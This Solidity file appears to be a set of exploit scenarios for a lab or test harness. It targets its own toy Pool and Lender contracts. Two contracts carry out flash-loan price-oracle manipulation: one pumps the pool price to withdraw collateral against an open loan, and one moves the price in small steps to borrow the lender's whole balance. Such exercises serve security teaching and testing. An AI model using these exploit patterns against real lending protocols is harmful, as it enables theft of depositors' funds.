// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario, FlashLender, IFlashBorrower} from "./Scenario.sol";
import {Token} from "../src/Token.sol";
import {Pool} from "../src/Pool.sol";
import {Lender} from "../src/Lender.sol";

/// Borrows honestly first, and then uses the raised price to take the collateral back.
contract TakeTheCollateralBack is Scenario {
    function exploit() internal override {
        Reclaimer reclaimer = new Reclaimer(flash, pool, lender);
        gem.transfer(address(reclaimer), 200e18);
        reclaimer.run();
    }
}

contract Reclaimer is IFlashBorrower {
    FlashLender immutable flash;
    Pool immutable pool;
    Lender immutable lender;
    Token immutable gem;
    Token immutable usd;
    address immutable boss;

    constructor(FlashLender flash_, Pool pool_, Lender lender_) {
        flash = flash_;
        pool = pool_;
        lender = lender_;
        gem = pool_.gem();
        usd = pool_.usd();
        boss = msg.sender;
    }

    function run() external {
        gem.approve(address(lender), 200e18);
        lender.deposit(200e18);
        lender.borrow(1_000e18);
        flash.flashLoan(20_000e18);
        usd.transfer(boss, usd.balanceOf(address(this)));
        gem.transfer(boss, gem.balanceOf(address(this)));
    }

    function onFlashLoan(uint256 amount) external {
        usd.approve(address(pool), amount);
        uint256 bought = pool.buyGem(amount, 0);
        // Leave only what the raised price says is needed.
        uint256 needed = 2_000e18 * 1e18 / pool.price() + 1;
        lender.withdraw(200e18 - needed);
        gem.approve(address(pool), bought);
        pool.sellGem(bought, 0);
        usd.transfer(address(flash), amount);
    }
}

/// Moves the price the same way in many small trades.
contract InSmallSteps is Scenario {
    function exploit() internal override {
        Stepper stepper = new Stepper(flash, pool, lender);
        gem.transfer(address(stepper), 200e18);
        stepper.run();
    }
}

contract Stepper is IFlashBorrower {
    FlashLender immutable flash;
    Pool immutable pool;
    Lender immutable lender;
    Token immutable gem;
    Token immutable usd;
    address immutable boss;

    constructor(FlashLender flash_, Pool pool_, Lender lender_) {
        flash = flash_;
        pool = pool_;
        lender = lender_;
        gem = pool_.gem();
        usd = pool_.usd();
        boss = msg.sender;
    }

    function run() external {
        flash.flashLoan(40_000e18);
        usd.transfer(boss, usd.balanceOf(address(this)));
    }

    function onFlashLoan(uint256 amount) external {
        usd.approve(address(pool), amount);
        uint256 bought;
        while (pool.price() < 100e18) {
            bought += pool.buyGem(pool.reserveUsd() / 10, 0);
        }

        gem.approve(address(lender), 200e18);
        lender.deposit(200e18);
        lender.borrow(usd.balanceOf(address(lender)));

        gem.approve(address(pool), bought);
        while (bought != 0) {
            uint256 step = pool.reserveGem() / 10;
            if (step > bought) step = bought;
            pool.sellGem(step, 0);
            bought -= step;
        }
        usd.transfer(address(flash), amount);
    }
}
